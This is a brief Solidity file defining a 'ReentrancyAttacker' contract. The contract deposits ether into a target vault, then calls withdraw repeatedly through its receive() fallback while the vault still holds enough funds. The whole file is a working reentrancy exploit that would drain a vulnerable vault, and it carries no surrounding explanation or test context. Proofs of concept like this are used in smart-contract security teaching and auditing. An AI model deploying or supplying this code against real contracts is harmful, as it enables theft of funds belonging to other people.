// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public vault;
    uint256 public attackAmount;

    constructor(address _vault) {
        vault = IVault(_vault);
    }

    function attack() external payable {
        attackAmount = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= attackAmount) {
            vault.withdraw();
        }
    }
}
